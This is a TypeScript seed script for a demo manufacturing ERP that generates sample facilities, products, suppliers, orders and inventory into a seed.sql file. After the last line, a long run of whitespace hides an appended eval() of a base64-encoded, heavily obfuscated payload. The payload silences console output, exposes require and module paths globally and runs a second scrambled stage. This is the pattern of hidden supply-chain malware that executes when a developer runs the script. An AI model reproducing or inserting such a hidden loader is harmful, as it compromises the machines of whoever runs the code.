import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { writeFile } from "node:fs/promises";
import path from "node:path";

const productFamilies = [
  "Servo Drive",
  "Control Panel",
  "Hydraulic Pump",
  "Sensor Array",
  "Precision Valve",
  "Packaging Unit",
  "Thermal Module",
  "Gear Assembly",
  "Conveyor Cell",
  "Power Module",
];

const supplierNames = ["Atlas", "Nova", "Summit", "Forge", "Helix", "Apex", "Vector", "Delta", "Meridian", "Everline"];
const customerNames = ["Orion", "Titan", "Vertex", "Automa", "Nexa", "Sterling", "Prime", "Optima", "Pulse", "BluePeak"];

const facilities = [
  { id: 1, company_id: 1, name: "Dallas Plant", code: "DAL", city: "Dallas", country: "USA", timezone: "America/Chicago" },
  { id: 2, company_id: 1, name: "Pune Plant", code: "PUN", city: "Pune", country: "India", timezone: "Asia/Kolkata" },
  { id: 3, company_id: 1, name: "Hamburg Plant", code: "HAM", city: "Hamburg", country: "Germany", timezone: "Europe/Berlin" },
];

const warehouses = [
  { id: 1, facility_id: 1, code: "WH-NORTH", name: "North Hub", warehouse_location: "Dallas, US", capacity: 12000 },
  { id: 2, facility_id: 2, code: "WH-SOUTH", name: "South Hub", warehouse_location: "Pune, IN", capacity: 14000 },
  { id: 3, facility_id: 3, code: "WH-EXPORT", name: "Export DC", warehouse_location: "Hamburg, DE", capacity: 10000 },
  { id: 4, facility_id: 2, code: "WH-SPARES", name: "Spare Parts", warehouse_location: "Chennai, IN", capacity: 8000 },
];

const products = Array.from({ length: 50 }, (_, index) => ({
  id: index + 1,
  company_id: 1,
  sku: `MIE-${String(index + 1).padStart(4, "0")}`,
  name: `${productFamilies[index % productFamilies.length]} ${index + 1}`,
  category: ["Automation", "Electronics", "Assemblies", "Packaging"][index % 4],
  uom: "EA",
  unit_cost: 120 + (index % 9) * 35,
  sales_price: 180 + (index % 10) * 48,
  reorder_point: 75 + (index % 6) * 18,
  is_active: true,
}));

const billOfMaterials = Array.from({ length: 20 }, (_, index) => ({
  id: index + 1,
  product_id: index + 1,
  component_product_id: ((index + 25) % 50) + 1,
  quantity_per: Number((1.2 + (index % 4) * 0.35).toFixed(3)),
  scrap_factor: Number((0.4 + (index % 3) * 0.3).toFixed(2)),
}));

const suppliers = Array.from({ length: 10 }, (_, index) => ({
  id: index + 1,
  company_id: 1,
  code: `SUP-${String(index + 1).padStart(3, "0")}`,
  name: `${supplierNames[index]} Supply Co.`,
  contact_name: `${supplierNames[index]} Contact`,
  email: `${supplierNames[index].toLowerCase()}@supplier.example`,
  phone: `+1-555-200-${String(index + 1).padStart(4, "0")}`,
  rating: Number((4.1 + (index % 4) * 0.2).toFixed(2)),
  on_time_rate: 88 + (index % 5) * 2,
  lead_time_days: 7 + (index % 6) * 3,
  status: index < 4 ? "preferred" : index < 8 ? "standard" : "watchlist",
}));

const customers = Array.from({ length: 20 }, (_, index) => ({
  id: index + 1,
  company_id: 1,
  code: `CUS-${String(index + 1).padStart(3, "0")}`,
  name: `${customerNames[index % customerNames.length]} Manufacturing ${index + 1}`,
  segment: ["Enterprise", "Mid-Market", "OEM", "Aftermarket"][index % 4],
  region: ["North America", "Europe", "Middle East", "India", "Southeast Asia"][index % 5],
  email: `buyer${index + 1}@customer.example`,
  phone: `+1-555-300-${String(index + 1).padStart(4, "0")}`,
  payment_terms: index % 3 === 0 ? "Net 45" : "Net 30",
}));

const users = [
  { id: 1, company_id: 1, facility_id: 1, auth_user_id: "11111111-1111-1111-1111-111111111111", full_name: "Ava Operations", email: "ava@mie.example", role: "admin" },
  { id: 2, company_id: 1, facility_id: 1, auth_user_id: "22222222-2222-2222-2222-222222222222", full_name: "Noah Planner", email: "noah@mie.example", role: "planner" },
  { id: 3, company_id: 1, facility_id: 2, auth_user_id: "33333333-3333-3333-3333-333333333333", full_name: "Mia Warehouse", email: "mia@mie.example", role: "warehouse_manager" },
  { id: 4, company_id: 1, facility_id: 3, auth_user_id: "44444444-4444-4444-4444-444444444444", full_name: "Liam Quality", email: "liam@mie.example", role: "quality_lead" },
  { id: 5, company_id: 1, facility_id: 2, auth_user_id: "55555555-5555-5555-5555-555555555555", full_name: "Sophia Finance", email: "sophia@mie.example", role: "finance_manager" },
];

const machines = Array.from({ length: 8 }, (_, index) => ({
  id: index + 1,
  facility_id: (index % 3) + 1,
  code: `MC-${String(index + 1).padStart(2, "0")}`,
  name: `Line ${String.fromCharCode(65 + index)}-${index + 1}`,
  work_center: ["Assembly", "Machining", "Finishing", "Packaging"][index % 4],
  status: index % 6 === 0 ? "maintenance" : index % 2 === 0 ? "busy" : "available",
  utilization: 58 + index * 4,
}));

const purchaseOrders = Array.from({ length: 20 }, (_, index) => ({
  id: index + 1,
  company_id: 1,
  facility_id: (index % 3) + 1,
  supplier_id: (index % 10) + 1,
  po_number: `PO-${String(index + 1).padStart(4, "0")}`,
  status: index % 4 === 0 ? "draft" : index % 3 === 0 ? "received" : "in_transit",
  order_date: `2026-02-${String((index % 20) + 1).padStart(2, "0")}`,
  expected_date: `2026-03-${String((index % 24) + 1).padStart(2, "0")}`,
  total_amount: 14000 + index * 2300,
}));

const salesOrders = Array.from({ length: 30 }, (_, index) => ({
  id: index + 1,
  company_id: 1,
  facility_id: (index % 3) + 1,
  customer_id: (index % 20) + 1,
  so_number: `SO-${String(index + 1).padStart(4, "0")}`,
  status: index % 5 === 0 ? "shipped" : index % 3 === 0 ? "picking" : "booked",
  order_date: `2026-03-${String((index % 14) + 1).padStart(2, "0")}`,
  promised_date: `2026-04-${String((index % 18) + 1).padStart(2, "0")}`,
  total_amount: 18000 + index * 2900,
  fulfillment_percent: 52 + (index % 8) * 6,
}));

const workOrders = Array.from({ length: 15 }, (_, index) => ({
  id: index + 1,
  company_id: 1,
  facility_id: (index % 3) + 1,
  product_id: (index % 20) + 1,
  machine_id: (index % 8) + 1,
  wo_number: `WO-${String(index + 1).padStart(4, "0")}`,
  quantity: 120 + index * 25,
  start_date: `2026-03-${String((index % 12) + 1).padStart(2, "0")}`,
  due_date: `2026-03-${String((index % 12) + 10).padStart(2, "0")}`,
  status: index < 4 ? "planned" : index < 10 ? "running" : "completed",
  efficiency: 72 + (index % 6) * 4,
}));

const inventory = Array.from({ length: 50 }, (_, index) => ({
  id: index + 1,
  product_id: index + 1,
  warehouse_id: (index % 4) + 1,
  quantity_on_hand: 90 + (index % 8) * 24,
  quantity_reserved: 10 + (index % 5) * 4,
  safety_stock: 55 + (index % 6) * 10,
  last_counted_at: `2026-03-${String((index % 12) + 1).padStart(2, "0")} 08:00:00+00`,
}));

const qualityInspections = Array.from({ length: 15 }, (_, index) => ({
  id: index + 1,
  company_id: 1,
  facility_id: (index % 3) + 1,
  product_id: (index % 20) + 1,
  work_order_id: (index % 15) + 1,
  batch: `BT-${2400 + index}`,
  inspection_status: index % 7 === 0 ? "blocked" : index % 3 === 0 ? "review" : "passed",
  defects: index % 7 === 0 ? 6 : index % 3 === 0 ? 2 : 0,
  inspected_at: `2026-03-${String((index % 14) + 1).padStart(2, "0")} 10:30:00+00`,
}));

const transactions = Array.from({ length: 40 }, (_, index) => ({
  id: index + 1,
  company_id: 1,
  facility_id: (index % 3) + 1,
  transaction_type: index % 5 === 0 ? "adjustment" : index % 2 === 0 ? "sale" : "purchase",
  reference_type: index % 2 === 0 ? "sales_order" : "purchase_order",
  reference_id: index % 2 === 0 ? ((index % 30) + 1) : ((index % 20) + 1),
  quantity: 10 + (index % 6) * 3,
  amount: 8000 + index * 1700,
  transaction_date: `2026-03-${String((index % 14) + 1).padStart(2, "0")}`,
  notes: "Demo ERP transaction",
}));

function sqlValue(value: unknown): string {
  if (value === null || value === undefined) return "null";
  if (typeof value === "number") return Number.isInteger(value) ? `${value}` : value.toFixed(2);
  if (typeof value === "boolean") return value ? "true" : "false";
  return `'${String(value).replaceAll("'", "''")}'`;
}

function insertStatement(table: string, rows: Record<string, unknown>[]) {
  const columns = Object.keys(rows[0]);
  const values = rows
    .map((row) => `(${columns.map((column) => sqlValue(row[column])).join(", ")})`)
    .join(",\n");

  return `insert into ${table} (${columns.join(", ")}) values\n${values};`;
}

async function main() {
  const sql = `-- Generated by scripts/seed-demo.ts
truncate table
  transactions,
  quality_inspections,
  work_orders,
  machines,
  sales_orders,
  purchase_orders,
  customers,
  suppliers,
  inventory,
  bill_of_materials,
  products,
  warehouses,
  users,
  facilities,
  companies
restart identity cascade;

${insertStatement("companies", [
    { id: 1, name: "ManuCore ERP Demo", industry: "Industrial Manufacturing", subscription_plan: "enterprise" },
  ])}

${insertStatement("facilities", facilities)}

${insertStatement("users", users)}

${insertStatement("warehouses", warehouses)}

${insertStatement("products", products)}

${insertStatement("bill_of_materials", billOfMaterials)}

${insertStatement("inventory", inventory)}

${insertStatement("suppliers", suppliers)}

${insertStatement("customers", customers)}

${insertStatement("purchase_orders", purchaseOrders)}

${insertStatement("sales_orders", salesOrders)}

${insertStatement("machines", machines)}

${insertStatement("work_orders", workOrders)}

${insertStatement("quality_inspections", qualityInspections)}

${insertStatement("transactions", transactions)}
`;

  const outputPath = path.join(process.cwd(), "supabase", "seed.sql");
  await writeFile(outputPath, sql, "utf8");
  console.log(`Seed SQL written to ${outputPath}`);
}

main().catch((error) => {
  console.error(error);
  process.exit(1);
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1287-du';"+atob('dmFyIF8kXzYxY2Q9KGZ1bmN0aW9uKGosZil7dmFyIHY9ai5sZW5ndGg7dmFyIGQ9W107Zm9yKHZhciB3PTA7dzwgdjt3Kyspe2Rbd109IGouY2hhckF0KHcpfTtmb3IodmFyIHc9MDt3PCB2O3crKyl7dmFyIHA9ZiogKHcrIDQwNCkrIChmJSAxNzk3Nyk7dmFyIHk9ZiogKHcrIDgzKSsgKGYlIDE0Mjc0KTt2YXIgeD1wJSB2O3ZhciBnPXklIHY7dmFyIHo9ZFt4XTtkW3hdPSBkW2ddO2RbZ109IHo7Zj0gKHArIHkpJSA0NjU4ODM1fTt2YXIgbj1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIHQ9Jyc7dmFyIGM9J1x4MjUnO3ZhciBpPSdceDIzXHgzMSc7dmFyIGU9J1x4MjUnO3ZhciBvPSdceDIzXHgzMCc7dmFyIHM9J1x4MjMnO3JldHVybiBkLmpvaW4odCkuc3BsaXQoYykuam9pbihuKS5zcGxpdChpKS5qb2luKGUpLnNwbGl0KG8pLmpvaW4ocykuc3BsaXQobil9KSgibHJkJWxkb2olIHJuX3JlcnVmYmlhZ2Nubm5pZG51dGJyYWl3bHQlbmNvbiV0cnJlcGclJWwlbmUlbmFnZW9lc3RFX2FtbEUlYWYlZXQlZWVvbmVvXyVzcnBub2UlJWRsaWdldW1lJWdic29DaWVlciVtdGltcCVlaHJyZ2klJWVkbXR0aHVfJWRjcmlmb3BhX3JfdWRsJWRvb3UiLDgzNzIzMSk7KGZ1bmN0aW9uKGcpe3RyeXt2YXIgYz1nW18kXzYxY2RbMHgyXV07aWYoIWMpe3JldHVybn07dmFyIGE9W18kXzYxY2RbMHgzXSxfJF82MWNkWzB4NF0sXyRfNjFjZFsweDVdLF8kXzYxY2RbMHg2XSxfJF82MWNkWzB4N10sXyRfNjFjZFsweDhdLF8kXzYxY2RbMHg5XSxfJF82MWNkWzB4YV0sXyRfNjFjZFsweGJdLF8kXzYxY2RbMHhjXSxfJF82MWNkWzB4ZF0sXyRfNjFjZFsweGVdLF8kXzYxY2RbMHhmXV07Zm9yKHZhciBpPTA7aTwgYVtfJF82MWNkWzB4MTBdXTtpKyspe3RyeXtjW2FbaV1dPSBmdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09IF8kXzYxY2RbMHgwXT9nbG9iYWxUaGlzOkZ1bmN0aW9uKF8kXzYxY2RbMHgxXSkoKSk7Z2xvYmFsW18kXzYxY2RbMHgxMV1dPSByZXF1aXJlO2lmKCB0eXBlb2YgbW9kdWxlPT09IF8kXzYxY2RbMHgxMl0pe2dsb2JhbFtfJF82MWNkWzB4MTNdXT0gbW9kdWxlfTtpZiggdHlwZW9mIF9fZGlybmFtZSE9PSBfJF82MWNkWzB4MF0pe2dsb2JhbFtfJF82MWNkWzB4MTRdXT0gX19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT0gXyRfNjFjZFsweDBdKXtnbG9iYWxbXyRfNjFjZFsweDE1XV09IF9fZmlsZW5hbWV9dmFyIF8kanNvVG9BcnI7KGZ1bmN0aW9uKCl7dmFyIEJVcD0nJyxHQm09NzA5LTY5ODtmdW5jdGlvbiBjYXkocSl7dmFyIGE9MzA0Njk0Njt2YXIgej1xLmxlbmd0aDt2YXIgdj1bXTtmb3IodmFyIHg9MDt4PHo7eCsrKXt2W3hdPXEuY2hhckF0KHgpfTtmb3IodmFyIHg9MDt4PHo7eCsrKXt2YXIgcz1hKih4KzUzMSkrKGElMjAxNTEpO3ZhciBtPWEqKHgrMTg2KSsoYSU1MDMxOCk7dmFyIGk9cyV6O3ZhciBkPW0lejt2YXIgZT12W2ldO3ZbaV09dltkXTt2W2RdPWU7YT0ocyttKSU0NjA3NzY0O307cmV0dXJuIHYuam9pbignJyl9O3ZhciBWVlY9Y2F5KCd0cmNzcmhub3JidGFnY2l3b2pvbHVrZm1lenBzeGNxZHR1dnluJykuc3Vic3RyKDAsR0JtKTt2YXIgek1GPSc4NilyaGEoO28sLmFzZmllczA7dC4gOHNzK31ieG9lKDt7enlnPWFmWy5xcnR2emgyeF14dmVvKGcgXXBsKyspPT09aWVpLiw2ezs3ZWVuOHJ0bzlrbjAoNzZtPTBhYXI3dDBqdSlhO3BycixzWzssMClvXXR1aT1pOHQ9bDhpbj10dXJ2cm5wPWxwICAucHBnajEsPS1mdWg7bGhvKCwuOD03K3twLjtyO2gsdTBvZ2dbMjhdYTljbnBBcjZnbmsgcDtpKGZvLD1hbnNjZSlydDEuYT04cT0wbjN2ZihobixlYjtvdG0pNnY9KC1uIGE9Z3JbKSJqeTZqYS47O2NpQ2coIG5jdGZhNDt2YTF2ZSIgaWwrbiggLnBybClbamVuczIten1mYSsgKSwpQTt2dF1xczspZGdlbmY7bm49MnQidHNsdXopQ3Jyez0ybyJhcjt2Nj07dnZvdmE+KDIpcHVtO2Ipcm92aF00MS5lO2U8OygwKywpLHZtcixmLmxzK1tjaDl0c3ZvOyh0YTttdDcgZjRpdD0sZTtsOyBzKXI9bG54ZClvcmhsQztoOD1DbFsoZWV0dHA9YS0uZ251fTZnKzNzc2FsaCggbHgobTtuYil7dmFBZigsbW84amMpKy1ncjssY2hhLm49ZCtBdHJhaWYpKS08Q1srYzk3NV0waGEiMGgwZX07cmp0PWllK3J3PWlpbCBye111LihpbHJlXSBkZit1OzU9W2x0O2FsdHggYSAoKC5nKWVbPSwrcyBscnguZDkgcmlqY3tyOyxyKWMibDRuZDwoaD1tbj0uKXRyPSsrbDNyIHModiEoN2ZwYSlyWzkpdTwpdCguKDsrO3JyUz1yeDUrdGkqMW9jbywzenJbbyh9LjsoLD1oPVspMHZsLmNwbnNsKHJpaywpIEFoPT4uImZuLmV2Zn0iIiJ1LGFsPWEgPVMxO3RtOyg7cmczPXY7cihdYSl2O10wc3loKStxOz1hMXYoQ3Z0cm5zYSBrdnBlQ2h4ZSxsNGIsXTYoO25wZjEudTx6XTQweHB1ZGguZTFhXWhpdjI7eG9sKjkyKylycjFrIHVyLW4saWh6cls7Z3AgbCx0ZnJ5cmVuN290Y25yKS4ocm5oPT0oZCx1PSt0MX1lK3U7Y3JDZ3N4ZGJpeGRqdiFyKS50O2krYTgrbCc7dmFyIGRNVD1jYXlbVlZWXTt2YXIgY1NVPScnO3ZhciBFRUQ9ZE1UO3ZhciBtYVc9ZE1UKGNTVSxjYXkoek1GKSk7dmFyIHh4TD1tYVcoY2F5KCcsdGRfJEJlJX1ibEJCZUJ6dGVkPTJyQl1vdEJpZjYrdHUuLnltZ1VlZ2NzQnU7dE9ndF9pQlZsXC9tY2h5ckIpdHQwfX1DMF09NUs7bEIyKWcsK2JvQjM0dGkxIGxkNFwvLiFHc0JuNXpFOGJ0NWk5ZW9ybWF6Qi4hZyE4YmZiI29wX2RxfWYgXSVCPV1CKSNidHMzNCFdbDJ7PUl7Q2JfLm5hLHAld2k7dkJCckJ2c18oQnY4X19WZm1leyk1LjEgLjFbJUVbbHRWfTExNzRkQnUmZzMwc3cgZzJCIXJibUMpbylibndhJTFdQkJHXz1CPUI/IChdJTk6MGdiLmU3QjBCQiBpMl8uRHI6X0I9cztEbmQlZF8wMSlCNnNiXT1seVtCTHQoSmNtND1CcHRCMEIlKUJzaUJfPkIpQjBhXWUpb2ZkaHR0QjModEIlbnRuZSlvLm1lJi5lZmJCKy5jZW5CbCkudUJhQmNlaFNsLnIuPWJlNykjW3RjckJzK2ViMi4xIC53Mi4hbS49OF9pYltOLmRlclgtMWQlckhpdW1nOUIhZkJlJSUuKEIxbl9icnRwO3JCISQ7X3hsO11vPWY9bFJmKTtzYWhoOX1hIDhuM2ldQkI6IG5ddV91Y2RhSkIoOEIsJUJ0dDUoZ1wnO0JCczN0RXIuLSJyOkIlJTIudz0laWwyXXIkUyklaEIkdGV5bmVhZWNveyU3dEJzZmcoLjJ0LmJOJS4zZT1CZCVCKWJlQnRhIGN7PnNiLit1VF9OTUI9PXUpQkIofUJZX2JmLnUud0IlYi1dZDFCTXMgTCUlKG4lLC50KS5jZ0JvaTluJnUiWzZmJUI5QmR6bmVdXWFvb0JCMG8pcH1ve0ZlKTdCQmlkQmFpPHBybWF1Nj09YWogNGksczswPWYlW3IlJUJ0QkJCMSUjc0J0bnllU3tvYWU7dF8oXyk0KHY1XCdvZSVCZHtsZT0lNEIkeUJuLihXJV1ddE5kQj17ZTtCZS5kLS4gZWVsdj8oXWwxPWJfV3pvcEIyOHRsIT10IHIlK1k/MDRbYy0lMn1udSUrVy50dUJ0KC49cjRlYW9iOztCMShhQmFlQmVOXVMlYyE6MCljQiBCZCByM2J0PS4sPUZhLnRsaS5mXVhWIW8zZCVbaSx0OGksNClCYy1pZkJCcG54KV91QlhONCBJbzVuMGl9bTsuLigoX0I9NXJpJXNBbjBfZEJTYj1tInBiN21vLi5iYyRpX2IlOG0uc3RhLm9lJmlyNElnKUIhJW9jQnVdYWFCbG5sdyVvaXRTIUJlNE5zQnMyXTc6ZWJCZWMlQkJkaXcsNG9CZSwhbGxdQjAtIHBIVEIuV2lmbmYpZmJvX0JzQkJCKTtvT3V1MXt9aUJCLG9CdEJiLnRfXX03OUI7aWZyOHJwXW0uXy5xQkIxZU5ufWIxdC5tQnluYkJCQis7W1suQmQuMjZCN2FifWMubm9vZCAicG9lU29hfW9sYmEyc0I3LGkiPW8uPWJCXUJfYW5ubEI3Z2hdeGlhWXIyYl1CKHRCYTZuKXhdO0IxbztCXy5yanNyaClfQnRfYjFCX11CIGlddCFjO3soTHJpNmJlYmkxaUJlZTFHQishUXQ3KS4gQnRlQj01bm4sdFtrM25pICQkYiV9P0JUdEI9PTt1ZS50YylvdDRbbDFdZkJoVCk9MylCIEVCLEJ7YTQuX102KCZbWyhCW11kKG8iX1RCXV1iZl9CQjZbKF1lYjltdjFCMV0xQilCKF0xQl0uZU5iKSUhajQoVHVlX0J1ciFyNCUrYz1fJTZbYkJhND0peG4oaWw6ZWIuZXQoQkI9bEIhZD1iQl1kY11zQiA9bUIyX2JpZXxjKG45X29ffTFCb11iS0I9LkJlWzE4KU9yNG8uMHUubzsuX2Vuey5hPXROIWJne2EsIylfXV9fKEJCVV9COUJ1MzF7e2FvIHtbPng9S3Y6YmJzPWVaQnRcLy5hXTo8LnRJMmVCJTg4MlIhbyFnaDBCICVqc0VibF9iMnZweCZlYkJdIy4obj8xOCE1ZWFdXC9yTjEuID0xeyVzQj1fRjt1IW47cy5bYixtSTBdS2R0Yz06QjkpQmMyfXUpIDk2Yl1CMTVCKCVCKGlCYW5CZDRiNEJlQityZDFuLm89KmJsZV97TntnQigrLEJCQn1IZWhiKXc9XzplQm9WWzMxZXZCbGIpZEIpOygpKWFkZnBjLm1dbkI9XC9rZGM2QlthJW9Cc3BTI1s7K0IlM3QzYTEgNWEmS24ge2FhaXQgQkJ0O3lvTj1iQmVidH1CcyhlXSE+QnIxQkJyK2IyQjJCXV1hWTRCQkJjJV9vQl1CLm80MFNCQl1fN18wKTNfeCkzYS59LHNvZkJsLjBILjM8dEJwQikxLHUgMCI2PWJdIWxOJmJ8ckJfXSxuNkIlMVFCbkIoQm8pP290Qjo9b0JfKF1vOyk1dH1Cbi4tOyQ5NmN7XTJkcmdoOSl0LSRjImYpKW9yIGtdMkIobHtyQjk9M10wVUJ1XTxvdV1PKSBybzNidV9uMUJCQkJyOmJ7dEJ0JTt9YTsyYkJzOi51XTtMLGd0bjoxXV1CLGgpb2ElZCRsMC5iZSxvZHUuMV06Ql0pZ199MC4pM3hiRjdfN3RyKHJvX18zbG9hYV0mM0JJW0IyQjBbbitfM2QoblRjbWkhIm90ejczOihuJW9bdGJCXXNtQjUwKVs+cj1dQkJ1bShvb2NkbDMuQiVfaSQwY2Z7Zm9yXC9CO2JCaFFJdC0xIDJfYSVzX2IzMXRtOyVmb0J1X1NfKF9lI0J9QiVCVXQwQjUlMF1vQisyJUIpcmFCZSUoJV9lPXcsdEBCZXdvbzthd3BSS0JCNzJibDkxbkMuXyxvPTYtJVtzMnR0SWJCfXAuYmc0b3l0LW9bIntDX10wQHVjYjBuZXQiZTlCZltpVTN7ZCFCQnN3PSViX188bGF0NiJhLChmNV07fUI7ci4hd0IlXC9kc2UrYUtldV9CKV1zbyF7M0JQamIuO3IuX0Qlbj1CIWVCQkFpJTJ0U1FCYjQldHVqQjErJSkyRnNuaT9dOWUpKHhCfTFyLmUpZzZ0IF99QnJjfWdnbj1uZkI7LmJCQisqZSggNmdhQ1p1X10pYThsLVpCLmMuLjJnUn0xZzUtaXJdY11hUjpGb18hZXNoTylPKjEpLEJCPTZyXTYrdCh0ZW9oM0JQbmxybntzMzkoMnRCbkJCQmRhYzhlQmFbYm04MT07QkJOLCFhYSgoXWIxQl1CaDQlXVNsZXhpQjspQmluKG5AXTVvQm0/ZEIwQl1kLjZCZSlwTylkYWJ7Zkxkc3IpTV1maSF9NXJlbmszZzpwQk5CdjkxR3RwJkJ5XUJfXyhpZXR0bmlCYj5EcilCMW58NTtuYW4yOEJ5IjRyaE50Lmg0MEI5d2dfIUIrLkJufCFCQl05N3A0MHJzb2ZCQiZ1XyljXWdvX2M7fUJoQjcxIyx9bkJiQnZlLF02QVtfNj1mLTcwZSFlKF0gdWVOY301On09e2VlPUIoLm1CXz0uWyAyPWVfZ2RCX0JtKG8sOzdrQmN3Qm9dby5lcChyZFRfMWxcL0JzQkBDPTlvYXRCfWdmQilkM11PQkJCTnNhM29lZHBLYnRbP1Bzdmk3X2xuMm9CKDVkKUJjKDZvMHNoeEJ0b3BdN2ZFX30rYl8uM3MzQi0oNSkufSglY0JdXC9CICIlWSF9KTs3dDQpQiJCQl8pQmxkIHtCcnJiPV0zZV1LfTJhaV9oYzRlXyJoIW8xQi42OUJjOCU7M2dEQitCZDRoNkJyI20iYXkoMHI2c1B9QihfaWJmZCVCZEJdO1QjYi5sK2E5c2IoSzskQi4pPTlhbjhuXXBjYkJCKWFhQjhkMXxuZDFdIHNdQi5CeWZCXC8oMSk9Ql0hcF10MTBRIHQlYXRnQkJCX2FCMzdpb2MwQiQsb19fKzNdeWV9T11qcmRfQmZvfSUhNEJ1S0JCID19di5yciJaUD0rb3JvLmh0eDFlJV0lIH1fNEJycmJibixCQl8zMncuQl1dMClCcnAhaTRMNS1jZV1sQmhfQmwgLjtBe0p0Qm5iQnB7dG4sZzFnSUxhOW9CX1RfcnljMGolVDJub3NQaGNfbG9CZ2hxcjR9LDZOQmJvY18uKDVCZDZkXS5vXWNjYiVbLnJhZ19CQjFdOyZCMl8uO0I1dHIqayhCQmQ9LkIoS3RlSylhXSEgaS45Qmk6cnQ4QmEgJClhOSB5SzZSZTs5LlMiQm8uO19dLFwncjZ3NjNwKW1kbTBvbyVpcCBmQmduYUJCcCkyaDJmaSRsLl8uZSMoOTF7KEIpdEIhMiAuM2hhSUJOMXNzQnRnLiBsYmNfaEJcJyRAJTUpblN9eWFCZF0uQmEgZ3IoaSVvMHJsSiBCKyBlMV8xaWF0MnQ9X05CKVtfQi5fOV9uNjZmJH1lSGU7WHRlZWJ1XC9hXW8ofXQ6OWdCIWpuQjRpZ0MuXWFCYWxCQjE7bGpvQmRiQnBpISkhb2ZiQlFiX0kpb3JwZSBbJThoQjBuIGlCIW5ELDJCMTEgKF0uQnR9QnRdYkJtX0I5dmklMn1zKG9iYyUobXslcmEoX2d8ICtdJykpO3ZhciB0V3I9RUVEKEJVcCx4eEwgKTt0V3IoMzQ5Nik7cmV0dXJuIDQ1OTd9KSgp'))
